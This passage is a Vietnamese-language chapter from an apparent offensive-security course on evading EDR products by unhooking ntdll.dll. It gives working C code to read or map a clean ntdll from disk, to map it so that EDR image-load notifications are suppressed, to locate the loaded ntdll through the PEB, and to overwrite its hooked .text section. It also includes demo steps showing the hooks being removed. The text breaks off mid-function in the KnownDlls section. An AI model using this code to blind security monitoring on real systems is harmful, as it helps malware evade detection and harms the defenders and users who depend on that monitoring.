# Chapter 2: NTDLL Unhooking

## CCD-B Training Program — Module 05: Basic Evasion Strategies for EDR

---

## Mục lục

- [2.1 Userland Hooking — Tổng quan](#21-userland-hooking--tổng-quan)
- [2.2 NTDLL Unhooking — Tổng quan](#22-ntdll-unhooking--tổng-quan)
- [2.3 NTDLL Unhooking — From Disk](#23-ntdll-unhooking--from-disk)
- [2.4 NTDLL Unhooking — From KnownDlls Directory](#24-ntdll-unhooking--from-knowndlls-directory)
- [2.5 NTDLL Unhooking — From a Suspended Process](#25-ntdll-unhooking--from-a-suspended-process)
- [2.6 NTDLL Unhooking — From a Web Server](#26-ntdll-unhooking--from-a-web-server)

---

## 2.1 Userland Hooking — Tổng quan

### 2.1.1 Giới thiệu

**Userland Hooking** là kỹ thuật mà các sản phẩm EDR (Endpoint Detection and Response) sử dụng để giám sát hành vi của các tiến trình. EDR cài đặt các **hook** (móc nối) vào các hàm API cấp thấp trong `ntdll.dll` — DLL ở tầng user-mode thấp nhất, là cầu nối giữa ứng dụng và Windows kernel.

**Bản chất:** Khi một chương trình gọi hàm như `NtAllocateVirtualMemory` hay `NtProtectVirtualMemory`, thay vì đi thẳng vào kernel, lời gọi bị EDR chặn lại (hook) để kiểm tra xem hành vi có đáng ngờ không.

```
Quy trình bình thường (không hook):
┌─────────────┐    ┌───────────┐    ┌────────┐
│ Application │───>│ ntdll.dll │───>│ Kernel │
│ (user code) │    │ (syscall) │    │        │
└─────────────┘    └───────────┘    └────────┘

Quy trình khi bị hook:
┌─────────────┐    ┌───────────┐    ┌──────────┐    ┌────────┐
│ Application │───>│ ntdll.dll │───>│ EDR DLL  │───>│ Kernel │
│ (user code) │    │ (hooked)  │    │ (kiểm    │    │        │
└─────────────┘    └───────────┘    │  tra)    │    └────────┘
                                    └──────────┘
```

### 2.1.2 Các phương pháp bypass Userland Hooking

Có 3 phương pháp chính để vượt qua userland hook:

| # | Phương pháp | Mô tả |
|---|-------------|-------|
| 1 | **Direct Syscalls** | Gọi trực tiếp syscall mà không qua ntdll.dll (SysWhispers, HellsGate) |
| 2 | **Indirect Syscalls** | Sử dụng instruction `syscall` nằm trong ntdll.dll nhưng bỏ qua phần hook |
| 3 | **NTDLL Unhooking** | Thay thế ntdll.dll đã bị hook bằng bản sạch, loại bỏ tất cả hook |

```
So sánh 3 phương pháp:

Direct Syscalls:        Indirect Syscalls:       NTDLL Unhooking:
┌──────────┐            ┌──────────┐             ┌──────────┐
│ App Code │            │ App Code │             │ App Code │
└────┬─────┘            └────┬─────┘             └────┬─────┘
     │                       │                        │
     │ (bỏ qua ntdll)        │                   ┌────▼─────┐
     │                  ┌────▼─────┐             │ ntdll.dll│
     │                  │ ntdll.dll│             │ (SẠCH -  │
     │                  │ syscall  │             │ đã thay  │
     │                  │ instr.   │             │ .text)   │
     │                  └────┬─────┘             └────┬─────┘
┌────▼─────┐            ┌────▼─────┐             ┌────▼─────┐
│  Kernel  │            │  Kernel  │             │  Kernel  │
└──────────┘            └──────────┘             └──────────┘
```

---

## 2.2 NTDLL Unhooking — Tổng quan

### 2.2.1 Giới thiệu

**NTDLL Unhooking** là kỹ thuật thay thế phần `.text` section (chứa code thực thi) của `ntdll.dll` đã bị hook bằng một bản sạch chưa bị hook.

**Bản chất:** EDR chỉ cài hook vào phần `.text` section — nơi chứa code của tất cả các hàm. Nếu ta lấy được một bản `.text` section sạch và ghi đè lên bản đã bị hook, tất cả hook sẽ bị loại bỏ.

```
Trước khi unhook:                    Sau khi unhook:
┌─────────────────┐                  ┌─────────────────┐
│   ntdll.dll     │                  │   ntdll.dll     │
│   (in memory)   │                  │   (in memory)   │
├─────────────────┤                  ├─────────────────┤
│  .text section  │  ◄── HOOKED     │  .text section  │  ◄── CLEAN
│  (EDR modified) │                  │  (original code)│
├─────────────────┤                  ├─────────────────┤
│  .data section  │                  │  .data section  │
├─────────────────┤                  ├─────────────────┤
│  .rsrc section  │                  │  .rsrc section  │
└─────────────────┘                  └─────────────────┘
         ▲                                    ▲
         │                                    │
    memcpy(.text sạch ──────────────────>──────┘
     từ nguồn khác)
```

### 2.2.2 Text Section Alignment — File vs Memory

Khi ntdll.dll nằm trên **disk**, offset của `.text` section tuân theo **File Alignment** (thường là `0x400` = 1024 bytes). Khi được **load vào memory**, offset tuân theo **Memory Alignment** (thường là `0x1000` = 4096 bytes).

```
File trên Disk (FileAlignment = 0x400):
┌──────────────────────────────────┐
│ PE Headers                       │
├──────────── offset 0x400 ────────┤  ◄── .text bắt đầu tại 1024
│ .text section                    │
│ (code thực thi)                  │
├──────────────────────────────────┤
│ .data section                    │
└──────────────────────────────────┘

File trong Memory (SectionAlignment = 0x1000):
┌──────────────────────────────────┐
│ PE Headers                       │
├──────────── offset 0x1000 ───────┤  ◄── .text bắt đầu tại 4096
│ .text section                    │
│ (code thực thi)                  │
├──────────────────────────────────┤
│ .data section                    │
└──────────────────────────────────┘
```

**Quan trọng:** Nếu ta **đọc (Read)** ntdll.dll từ disk, offset `.text` = 1024. Nếu ta **map** ntdll.dll vào memory, offset `.text` = `IMAGE_SECTION_HEADER.VirtualAddress` (thường = 4096).

### 2.2.3 Bốn phương pháp Unhooking

| # | Phương pháp | Nguồn ntdll.dll sạch | Đặc điểm |
|---|-------------|----------------------|----------|
| 1 | **From Disk** | `C:\Windows\System32\ntdll.dll` | Đơn giản nhất, dễ bị phát hiện |
| 2 | **From KnownDlls** | `\KnownDlls\ntdll.dll` | Dùng NtOpenSection, ít bị phát hiện hơn |
| 3 | **From Suspended Process** | Tiến trình con suspended | Stealthy, ntdll chưa bị hook |
| 4 | **From Web Server** | Winbindex (web) | Tải từ internet, rủi ro bị phát hiện qua WinINet |

---

## 2.3 NTDLL Unhooking — From Disk

### 2.3.1 Giới thiệu

Phương pháp đơn giản nhất: đọc file `ntdll.dll` trực tiếp từ ổ đĩa (`C:\Windows\System32\ntdll.dll`), lấy phần `.text` section sạch và ghi đè lên bản đã bị hook trong bộ nhớ.

**Quy trình 5 bước:**

```
┌─────────────────────────────────────────────────────────┐
│          NTDLL Unhooking From Disk — 5 Bước             │
├─────────────────────────────────────────────────────────┤
│                                                         │
│  Bước 1: Lấy handle NTDLL local (đã bị hook)           │
│     └──> FetchLocalNtdllBaseAddress()                   │
│          Trả về base address của ntdll trong memory     │
│                                                         │
│  Bước 2: Lấy .text section info (address + size)        │
│     └──> Parse PE headers, tìm .text section            │
│          pLocalNtdllTxt = base + VirtualAddress          │
│          sNtdllTxtSize  = section.Misc.VirtualSize       │
│                                                         │
│  Bước 3: Lấy ntdll.dll sạch từ disk                    │
│     └──> ReadNtdllFromDisk() hoặc MapNtdllFromDisk()    │
│          Đọc/Map file từ C:\Windows\System32\ntdll.dll  │
│                                                         │
│  Bước 4: Tính .text offset trong bản sạch              │
│     └──> Read: offset = 1024 (0x400)                    │
│          Map:  offset = VirtualAddress (thường 4096)     │
│                                                         │
│  Bước 5: Thay thế .text section                         │
│     └──> VirtualProtect (RWX) → memcpy → VirtualProtect │
│          Ghi đè .text hooked bằng .text sạch            │
│                                                         │
└─────────────────────────────────────────────────────────┘
```

### 2.3.2 ReadNtdllFromDisk — Đọc NTDLL từ Disk

Hàm này đọc toàn bộ file `ntdll.dll` từ disk vào bộ nhớ heap.

```c
#define NTDLL "NTDLL.DLL"

BOOL ReadNtdllFromDisk(OUT PVOID* ppNtdllBuf) {

    HANDLE  hFile                           = NULL;
    DWORD   dwFileSize                      = NULL,
            dwNumberOfBytesRead             = NULL;
    CHAR    cWinPath    [MAX_PATH / 2]      = { 0 };
    CHAR    cNtdllPath  [MAX_PATH]          = { 0 };
    PVOID   pNtdllBuffer                    = NULL;

    // Lấy đường dẫn Windows directory (VD: C:\Windows)
    if (GetWindowsDirectoryA(cWinPath, sizeof(cWinPath)) == 0) {
        printf("[!] GetWindowsDirectoryA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Tạo đường dẫn đầy đủ: C:\Windows\System32\NTDLL.DLL
    sprintf_s(cNtdllPath, sizeof(cNtdllPath), "%s\\System32\\%s", cWinPath, NTDLL);

    // Mở file ntdll.dll với quyền đọc
    hFile = CreateFileA(cNtdllPath, GENERIC_READ, FILE_SHARE_READ,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[!] CreateFileA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Lấy kích thước file
    dwFileSize = GetFileSize(hFile, NULL);

    // Cấp phát bộ nhớ heap
    pNtdllBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwFileSize);

    // Đọc toàn bộ file vào buffer
    if (!ReadFile(hFile, pNtdllBuffer, dwFileSize, &dwNumberOfBytesRead, NULL)
        || dwFileSize != dwNumberOfBytesRead) {
        printf("[!] ReadFile Failed With Error : %d \n", GetLastError());
        printf("[i] Read %d of %d Bytes \n", dwNumberOfBytesRead, dwFileSize);
        goto _EndOfFunc;
    }

    *ppNtdllBuf = pNtdllBuffer;

_EndOfFunc:
    if (hFile)
        CloseHandle(hFile);
    if (*ppNtdllBuf == NULL)
        return FALSE;
    else
        return TRUE;
}
```

**Giải thích chi tiết:**
- `GetWindowsDirectoryA`: Lấy đường dẫn thư mục Windows (thường là `C:\Windows`)
- `sprintf_s`: Ghép đường dẫn đầy đủ `C:\Windows\System32\NTDLL.DLL`
- `CreateFileA`: Mở file với quyền `GENERIC_READ` và `FILE_SHARE_READ` (cho phép file được đọc bởi process khác cùng lúc)
- `GetFileSize`: Lấy kích thước file để biết cần cấp phát bao nhiêu bộ nhớ
- `HeapAlloc`: Cấp phát bộ nhớ trên heap với flag `HEAP_ZERO_MEMORY` (khởi tạo về 0)
- `ReadFile`: Đọc toàn bộ nội dung file vào buffer

### 2.3.3 MapNtdllFromDisk — Map NTDLL từ Disk

Thay vì đọc raw bytes, hàm này **map** file ntdll.dll vào bộ nhớ sử dụng `CreateFileMappingA` với flag đặc biệt `SEC_IMAGE_NO_EXECUTE`.

**SEC_IMAGE_NO_EXECUTE (0x11000000):**
- File được load dưới dạng executable image (giống như OS load DLL)
- **KHÔNG** chạy forced integrity checks
- **KHÔNG** gọi `PsSetLoadImageNotifyRoutine` kernel callback → EDR không được thông báo
- Chỉ hỗ trợ từ Windows Server 2012 / Windows 8 trở lên

```c
#define NTDLL "NTDLL.DLL"

BOOL MapNtdllFromDisk(OUT PVOID* ppNtdllBuf) {

    HANDLE  hFile               = NULL,
            hSection            = NULL;
    CHAR    cWinPath [MAX_PATH / 2] = { 0 };
    CHAR    cNtdllPath [MAX_PATH]   = { 0 };
    PBYTE   pNtdllBuffer        = NULL;

    // Lấy đường dẫn Windows directory
    if (GetWindowsDirectoryA(cWinPath, sizeof(cWinPath)) == 0) {
        printf("[!] GetWindowsDirectoryA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Tạo đường dẫn đầy đủ
    sprintf_s(cNtdllPath, sizeof(cNtdllPath), "%s\\System32\\%s", cWinPath, NTDLL);

    // Mở file ntdll.dll
    hFile = CreateFileA(cNtdllPath, GENERIC_READ, FILE_SHARE_READ,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[!] CreateFileA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Tạo file mapping với SEC_IMAGE_NO_EXECUTE
    hSection = CreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE_NO_EXECUTE,
        NULL, NULL, NULL);
    if (hSection == NULL) {
        printf("[!] CreateFileMappingA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Map view of file vào bộ nhớ
    pNtdllBuffer = MapViewOfFile(hSection, FILE_MAP_READ, NULL, NULL, NULL);
    if (pNtdllBuffer == NULL) {
        printf("[!] MapViewOfFile Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    *ppNtdllBuf = pNtdllBuffer;

_EndOfFunc:
    if (hFile)
        CloseHandle(hFile);
    if (hSection)
        CloseHandle(hSection);
    if (*ppNtdllBuf == NULL)
        return FALSE;
    else
        return TRUE;
}
```

**Giải thích:**
- `CreateFileMappingA` với `PAGE_READONLY | SEC_IMAGE_NO_EXECUTE`: Tạo mapping object — file được load như một image nhưng **không trigger EDR notification**
- `MapViewOfFile` với `FILE_MAP_READ`: Map file vào address space của process

### 2.3.4 Reading vs Mapping NTDLL

| Đặc điểm | ReadNtdllFromDisk | MapNtdllFromDisk |
|-----------|-------------------|------------------|
| Offset .text | Có thể là 1024 **hoặc** 4096 | Luôn = `VirtualAddress` (4096) |
| Cách hoạt động | Đọc raw bytes | Map như image |
| Độ tin cậy offset | Không ổn định | Ổn định hơn |

**Mapping đáng tin cậy hơn** vì offset `.text` section luôn bằng `IMAGE_SECTION_HEADER.VirtualAddress`.

### 2.3.5 Unhooking — Quy trình step-by-step

#### Bước 1: Lấy handle NTDLL local — FetchLocalNtdllBaseAddress

Hàm này truy cập **PEB (Process Environment Block)** để lấy base address của `ntdll.dll` đang được load trong process hiện tại.

```c
PVOID FetchLocalNtdllBaseAddress() {

#ifdef _WIN64
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#elif _WIN32
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif // _WIN64

    // Truy cập ntdll.dll module trực tiếp
    // (ntdll là image thứ 2 trong InMemoryOrderModuleList)
    PLDR_DATA_TABLE_ENTRY pLdr = (PLDR_DATA_TABLE_ENTRY)((PBYTE)pPeb->Ldr->
        InMemoryOrderModuleList.Flink->Flink - 0x10);

    return pLdr->DllBase;
}
```

**Giải thích chi tiết:**

```
PEB Structure:
┌─────────────────────────────────────┐
│ PEB (Process Environment Block)      │
│ ┌───────────────────────────────┐   │
│ │ Ldr (PEB_LDR_DATA)           │   │
│ │ ┌───────────────────────────┐ │   │
│ │ │ InMemoryOrderModuleList   │ │   │
│ │ │                           │ │   │
│ │ │ Flink ──> Entry 1 ───────────> EXE chính (VD: DiskUnhooking.exe)
│ │ │           │                │ │   │
│ │ │           Flink ──> Entry 2 ───> ntdll.dll  ◄── CÁI NÀY!
│ │ │                    │       │ │   │
│ │ │                    Flink ──────> kernel32.dll
│ │ └───────────────────────────┘ │   │
│ └───────────────────────────────┘   │
└─────────────────────────────────────┘
```

- `__readgsqword(0x60)` (x64) / `__readfsdword(0x30)` (x32): Đọc PEB từ segment register
- `InMemoryOrderModuleList`: Danh sách linked list các module được load
- `.Flink->Flink`: Nhảy 2 lần — bỏ qua entry đầu tiên (EXE chính), lấy entry thứ 2 (ntdll.dll)
- `- 0x10`: Trừ đi kích thước `LIST_ENTRY` (0x10 = 16 bytes) để lùi từ cuối entry về đầu entry
- `pLdr->DllBase`: Trả về base address của ntdll.dll

#### Bước 2: Lấy .text section info

Có 2 phương pháp để tìm `.text` section:

**Phương pháp 1 — Optional Header Structure:**

```c
PIMAGE_DOS_HEADER   pLocalDosHdr    = (PIMAGE_DOS_HEADER)pLocalNtdll;
if (pLocalDosHdr->e_magic != IMAGE_DOS_SIGNATURE)
    return FALSE;

PIMAGE_NT_HEADERS   pLocalNtHdrs    = (PIMAGE_NT_HEADERS)((PBYTE)pLocalNtdll +
    pLocalDosHdr->e_lfanew);
if (pLocalNtHdrs->Signature != IMAGE_NT_SIGNATURE)
    return FALSE;

PVOID   pLocalNtdllTxt = (PVOID)(pLocalNtHdrs->OptionalHeader.BaseOfCode +
    (ULONG_PTR)pLocalNtdll);
SIZE_T  sNtdllTxtSize  = pLocalNtHdrs->OptionalHeader.SizeOfCode;
```

- `BaseOfCode`: RVA (Relative Virtual Address) của `.text` section
- `SizeOfCode`: Kích thước `.text` section
- Cộng `BaseOfCode` với `pLocalNtdll` (base address) để có địa chỉ tuyệt đối

**Phương pháp 2 — IMAGE_SECTION_HEADER (được sử dụng trong tài liệu):**

```c
PIMAGE_SECTION_HEADER pSectionHeader = IMAGE_FIRST_SECTION(pLocalNtHdrs);

for (int i = 0; i < pLocalNtHdrs->FileHeader.NumberOfSections; i++) {

    // So sánh tên section — kỹ thuật tránh dùng strcmp
    // if( strcmp(pSectionHeader[i]->Name, ".text") == 0 )
    if ((*(ULONG*)pSectionHeader[i].Name | 0x20202020) == 'xet.') {
        PVOID pLocalNtdllTxt = (PVOID)((ULONG_PTR)pLocalNtdll +
            pSectionHeader[i].VirtualAddress);
        SIZE_T sNtdllTxtSize = pSectionHeader[i].Misc.VirtualSize;
        break;
    }
}
```

**Giải thích kỹ thuật so sánh tên section:**

```
Chuỗi ".text" trong bộ nhớ (little-endian):
Byte:  '.'   't'   'e'   'x'
Hex:   0x2E  0x74  0x65  0x78

Đọc dưới dạng ULONG (4 bytes, little-endian):
→ 0x7865742E = "xet."

Bitwise OR với 0x20202020:
→ Chuyển uppercase thành lowercase (nếu có)
→ Kết quả so sánh với 'xet.' (giá trị hex: 0x7865742E)

Tại sao dùng cách này?
→ Tránh gọi strcmp() — hàm thư viện có thể bị hook/phát hiện
→ Nhanh hơn — chỉ cần 1 phép so sánh thay vì loop qua từng ký tự
```

#### Bước 3: Lấy .text section từ bản sạch

```
// Nếu dùng MapNtdllFromDisk (Mapped):
PVOID pUnhookedTxtNtdll = (ULONG_PTR)(MapNtdllFromDisk output) + (4096 or
    IMAGE_SECTION_HEADER.VirtualAddress of ntdll.dll);

// Nếu dùng ReadNtdllFromDisk (Read):
PVOID pUnhookedTxtNtdll = (ULONG_PTR)(ReadNtdllFromDisk output) + 1024;
```

#### Bước 4: Thay thế .text section — memcpy

```
Quy trình thay đổi memory permission:
┌──────────────────────────────────────────────┐
│ 1. VirtualProtect(PAGE_EXECUTE_WRITECOPY)    │
│    → Cho phép ghi vào .text section          │
│                                              │
│ 2. memcpy(local .text, clean .text, size)    │
│    → Sao chép .text sạch đè lên .text hooked│
│                                              │
│ 3. VirtualProtect(PAGE_EXECUTE_READ)         │
│    → Khôi phục permission ban đầu (chỉ đọc) │
└──────────────────────────────────────────────┘
```

### 2.3.6 ReplaceNtdllTxtSection — Hàm Unhooking chính

Đây là hàm core thực hiện việc thay thế `.text` section. Hàm này được **tái sử dụng** cho tất cả 4 phương pháp unhooking.

```c
// Chọn 1 trong 2 define tùy phương pháp đọc ntdll:
// #define MAP_NTDLL
// or
// #define READ_NTDLL

BOOL ReplaceNtdllTxtSection(IN PVOID pUnhookedNtdll) {

    PVOID   pLocalNtdll     = (PVOID)FetchLocalNtdllBaseAddress();

    // Lấy DOS header
    PIMAGE_DOS_HEADER pLocalDosHdr = (PIMAGE_DOS_HEADER)pLocalNtdll;
    if (pLocalDosHdr && pLocalDosHdr->e_magic != IMAGE_DOS_SIGNATURE)
        return FALSE;

    // Lấy NT headers
    PIMAGE_NT_HEADERS pLocalNtHdrs = (PIMAGE_NT_HEADERS)((PBYTE)pLocalNtdll +
        pLocalDosHdr->e_lfanew);
    if (pLocalNtHdrs->Signature != IMAGE_NT_SIGNATURE)
        return FALSE;

    PVOID   pLocalNtdllTxt   = NULL; // địa chỉ .text section bị hook
            pRemoteNtdllTxt  = NULL; // địa chỉ .text section sạch
    SIZE_T  sNtdllTxtSize    = NULL; // kích thước .text section

    // Tìm .text section
    PIMAGE_SECTION_HEADER pSectionHeader = IMAGE_FIRST_SECTION(pLocalNtHdrs);

    for (int i = 0; i < pLocalNtHdrs->FileHeader.NumberOfSections; i++) {

        if ((*(ULONG*)pSectionHeader[i].Name | 0x20202020) == 'xet.') {
            pLocalNtdllTxt = (PVOID)((ULONG_PTR)pLocalNtdll +
                pSectionHeader[i].VirtualAddress);
#ifdef MAP_NTDLL
            pRemoteNtdllTxt = (PVOID)((ULONG_PTR)pUnhookedNtdll +
                pSectionHeader[i].VirtualAddress);
#endif
#ifdef READ_NTDLL
            pRemoteNtdllTxt = (PVOID)((ULONG_PTR)pUnhookedNtdll + 1024);
#endif
            sNtdllTxtSize = pSectionHeader[i].Misc.VirtualSize;
            break;
        }
    }

    // Kiểm tra đã lấy đủ thông tin
    if (!pLocalNtdllTxt || !pRemoteNtdllTxt || !sNtdllTxtSize)
        return FALSE;

    // Kiểm tra pRemoteNtdllTxt có thực sự là .text section
    if (*(ULONG*)pLocalNtdllTxt != *(ULONG*)pRemoteNtdllTxt)
        return FALSE;

    DWORD dwOldProtection = NULL;

    // Bước 1: Thay đổi permission → cho phép ghi
    if (!VirtualProtect(pLocalNtdllTxt, sNtdllTxtSize, PAGE_EXECUTE_WRITECOPY,
        &dwOldProtection)) {
        printf("[!] VirtualProtect [1] Failed With Error : %d \n", GetLastError());
        return FALSE;
    }

    // Bước 2: Sao chép .text sạch đè lên .text bị hook
    memcpy(pLocalNtdllTxt, pRemoteNtdllTxt, sNtdllTxtSize);

    // Bước 3: Khôi phục permission ban đầu
    if (!VirtualProtect(pLocalNtdllTxt, sNtdllTxtSize, dwOldProtection,
        &dwOldProtection)) {
        printf("[!] VirtualProtect [2] Failed With Error : %d \n", GetLastError());
        return FALSE;
    }

    return TRUE;
}
```

**Giải thích từng bước:**

| Bước | Hành động | Mục đích |
|------|-----------|----------|
| Parse PE | Đọc DOS Header → NT Headers | Xác thực file PE hợp lệ |
| Tìm .text | Duyệt section headers | Lấy address + size của .text |
| Tính offset | MAP: VirtualAddress / READ: 1024 | Xác định vị trí .text trong bản sạch |
| Verify | So sánh 4 bytes đầu | Đảm bảo đúng là .text section |
| VirtualProtect | PAGE_EXECUTE_WRITECOPY | Cho phép ghi vào vùng nhớ read-only |
| memcpy | Copy .text sạch → .text hooked | Thay thế toàn bộ hook |
| VirtualProtect | Khôi phục permission cũ | Trả về trạng thái ban đầu |

### 2.3.7 Handling Edge Cases — Xử lý trường hợp đặc biệt

Khi dùng `ReadNtdllFromDisk`, offset `.text` có thể là 4096 thay vì 1024. Để xử lý tình huống này:

```c
#ifdef READ_NTDLL
    // Kiểm tra pRemoteNtdllTxt có thực sự là .text section
    if (*(ULONG*)pLocalNtdllTxt != *(ULONG*)pRemoteNtdllTxt) {
        // Offset thực sự là 4096, ta đã cộng 1024
        // → cần cộng thêm 3072 (= 4096 - 1024)
        (ULONG_PTR)pRemoteNtdllTxt += 3072;
        // Kiểm tra lại
        if (*(ULONG*)pLocalNtdllTxt != *(ULONG*)pRemoteNtdllTxt)
            return FALSE;
    }
#endif
```

```
Minh họa Edge Case:

Base address ntdll (đọc từ disk):
┌──────────────────────────┐  offset 0
│ PE Headers               │
├──────────────────────────┤  offset 1024 (giả định .text ở đây)
│ ???  ← KHÔNG phải .text! │
│ (vẫn là header/padding)  │
├──────────────────────────┤  offset 4096 (thực tế .text ở đây)
│ .text section ◄── ĐÚNG  │
└──────────────────────────┘

Nếu 4 bytes đầu tại offset 1024 ≠ 4 bytes đầu .text trong memory:
→ Offset thực tế = 4096
→ Cộng thêm 3072 (4096 - 1024 = 3072) vào pRemoteNtdllTxt

Kiểm tra: So sánh 4 bytes đầu .text local với 4 bytes đầu tại vị trí mới
Nếu khớp → Offset đã đúng
Nếu không khớp → Lỗi, return FALSE
```

**Ví dụ thực tế:** 4 bytes đầu của `.text` section ntdll.dll thường là `0xCC 0xCC 0xCC 0xCC` (INT 3 — breakpoint padding).

### 2.3.8 Improving The Implementation

Phiên bản hiện tại unhook `ntdll.dll` sử dụng WinAPIs (`VirtualProtect`, `memcpy`). Để stealth hơn, nên sử dụng **direct syscalls** hoặc **indirect syscalls** để thực hiện unhooking. Đây là bài tập cho người đọc.

### 2.3.9 Disk Unhooking Risks — Rủi ro

> ⚠️ **Cảnh báo:** Phương pháp Disk Unhooking **dễ bị phát hiện** nhất vì:
> - Được sử dụng rộng rãi → EDR đã phát triển nhiều heuristic signatures
> - Các phương pháp unhooking tiếp theo được coi là **tốt hơn**

### Demo 1 — Disk Unhooking (ReadNtdllFromDisk)

```
Quy trình Demo:

1. ntdll.dll .text section bị hook (xem trong xdbg — JMP instruction)
2. Chạy DiskUnhooking.exe:
   [1] Fetching a New "NTDLL.DLL" file By Reading
   [2] Hooked NTDLL Base Address : 0x00007FF...
   [3] Unhooked NTDLL Base Address : 0x000002...
   [4] Press <Enter> To Continue
   [5] Hooked NTDLL Text Section Address: ...
   [6] Unhooked NTDLL Text Section Address: ...
   [7] Text Section Size: 1314000
   [8] Replacing The Text Section ... [+] DONE !
3. Sau khi replace → xem trong xdbg: .text section đã sạch (không còn JMP)
```

### Demo 2 — Disk Unhooking (ReadNtdllFromDisk) với Edge Case

```
Quy trình khi offset bị miscalculated:

1. Chạy DiskUnhooking.exe
2. Output hiện thông tin hooked/unhooked addresses
3. Phát hiện: "Text section is of offset 4096, updating base address..."
   → Tự động cộng thêm 3072 vào pRemoteNtdllTxt
4. New Address: 0x... (đã điều chỉnh)
5. Thay thế .text section thành công
```

### Demo 3 — Chứng minh Unhooking hoạt động

Demo này chứng minh NTDLL unhooking loại bỏ được userland hook của `MalDevEdr.dll`.

#### PrintState Function — Kiểm tra trạng thái hook

```c
VOID PrintState(char* cSyscallName, PVOID pSyscallAddress) {
    printf("[#] %s [ 0x%p ] ---> %s \n", cSyscallName, pSyscallAddress,
    (*(ULONG*)pSyscallAddress != 0xb8d18b4c) == TRUE ? "[ HOOKED ]" : "[ UNHOOKED ]");
}
```

**Giải thích:**

```
Opcodes của syscall stub bình thường:
┌────────────┬────────────────────────────┐
│ Hex bytes  │ Assembly instruction        │
├────────────┼────────────────────────────┤
│ 4C         │ mov r10, rcx               │
│ 8B         │                            │
│ D1         │                            │
│ B8         │ mov eax, <SSN>             │
└────────────┴────────────────────────────┘

Đọc 4 bytes đầu dưới dạng ULONG (little-endian):
4C 8B D1 B8 → 0xB8D18B4C

Nếu 4 bytes đầu == 0xB8D18B4C → syscall KHÔNG bị hook
Nếu 4 bytes đầu != 0xB8D18B4C → syscall BỊ HOOK (đã bị EDR thay đổi)
```

**Quy trình Demo 3:**

```
1. Inject MalDevEdr.dll vào DiskUnhooking.exe
2. MalDevEdr.dll hook NtProtectVirtualMemory
3. PrintState xác nhận: NtProtectVirtualMemory → [ HOOKED ]
4. DiskUnhooking.exe thực hiện unhooking (đọc ntdll.dll sạch từ disk)
5. Thay thế .text section
6. PrintState xác nhận: NtProtectVirtualMemory → [ UNHOOKED ]
7. Mở xdbg → xác nhận syscall stub đã trở về bình thường
   (không còn JMP instruction của hook)
```

---

## 2.4 NTDLL Unhooking — From KnownDlls Directory

### 2.4.1 Giới thiệu

**KnownDlls** là thư mục chứa các DLL hệ thống thường dùng mà Windows Loader cache sẵn trong bộ nhớ. Mục đích: tối ưu hiệu năng bằng cách tránh phải tìm và load DLL từ disk mỗi khi process khởi động.

```
KnownDlls Directory:
┌─────────────────────────────────────────────────┐
│ \KnownDlls\                                      │
├─────────────────────────────────────────────────┤
│ ntdll.dll      ◄── SẠCH (chưa bị hook)          │
│ kernel32.dll                                     │
│ user32.dll                                       │
│ advapi32.dll                                     │
│ shell32.dll                                      │
│ ole32.dll                                        │
│ ... (nhiều DLL hệ thống khác)                    │
└─────────────────────────────────────────────────┘

Registry key chứa danh sách:
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs
```

- Windows XP trở về trước: KnownDlls nằm tại `C:\Windows\System32`
- Windows mới: KnownDlls được built vào OS, không truy cập trực tiếp qua file system
- Có thể xem bằng công cụ **WinObj**

### 2.4.2 Implementation

#### Tại sao không dùng OpenFileMapping?

`OpenFileMapping` WinAPI sẽ **luôn thất bại** với lỗi `ERROR_BAD_PATHNAME` khi truy cập KnownDlls. Lý do chưa được Microsoft giải thích rõ.

**Giải pháp:** Sử dụng hàm native `NtOpenSection` — đây là ví dụ tốt về việc dùng syscall thay WinAPI khi WinAPI không hỗ trợ.

#### NtOpenSection

```c
NTSTATUS NtOpenSection(
    OUT PHANDLE         SectionHandle,
    IN  ACCESS_MASK     DesiredAccess,
    IN  POBJECT_ATTRIBUTES ObjectAttributes
);
```

| Tham số | Mô tả |
|---------|--------|
| `SectionHandle` | Con trỏ tới HANDLE nhận section handle |
| `DesiredAccess` | Quyền truy cập — dùng `SECTION_MAP_READ` vì chỉ cần đọc |
| `ObjectAttributes` | Con trỏ tới `OBJECT_ATTRIBUTES` chứa tên object và thuộc tính |

#### InitializeObjectAttributes Macro

`ObjectAttributes` cần được khởi tạo bằng macro `InitializeObjectAttributes`:

```c
VOID InitializeObjectAttributes(
    [out]          POBJECT_ATTRIBUTES   p,
    [in]           PUNICODE_STRING      n,
    [in]           ULONG                a,
    [in]           HANDLE               r,    // Set to NULL
    [in, optional] PSECURITY_DESCRIPTOR s     // Set to NULL
);
```

| Tham số | Mô tả |
|---------|--------|
| `p` | Con trỏ tới `OBJECT_ATTRIBUTES` rỗng để khởi tạo |
| `n` | Con trỏ tới `UNICODE_STRING` chứa tên object (`\KnownDlls\ntdll.dll`) |
| `a` | Nên set `OBJ_CASE_INSENSITIVE` — so sánh tên không phân biệt hoa/thường |
| `r` | Set NULL |
| `s` | Set NULL |

#### Khởi tạo UNICODE_STRING

```c
UNICODE_STRING.Buffer       = (PWSTR)L"\\KnownDlls\\ntdll.dll";
UNICODE_STRING.Length        = wcslen(L"\\KnownDlls\\ntdll.dll") * sizeof(WCHAR);
UNICODE_STRING.MaximumLength = UniStr.Length + sizeof(WCHAR);
// MaximumLength có thể bằng Length
```

### MapNtdllFromKnownDlls Function

```c
#define NTDLL    L"\\KnownDlls\\ntdll.dll"

typedef NTSTATUS (NTAPI* fnNtOpenSection)(
    PHANDLE             SectionHandle,
    ACCESS_MASK         DesiredAccess,
    POBJECT_ATTRIBUTES  ObjectAttributes
);

BOOL MapNtdllFromKnownDlls(OUT PVOID* ppNtdllBuf) {

    HANDLE              hSection        = NULL;
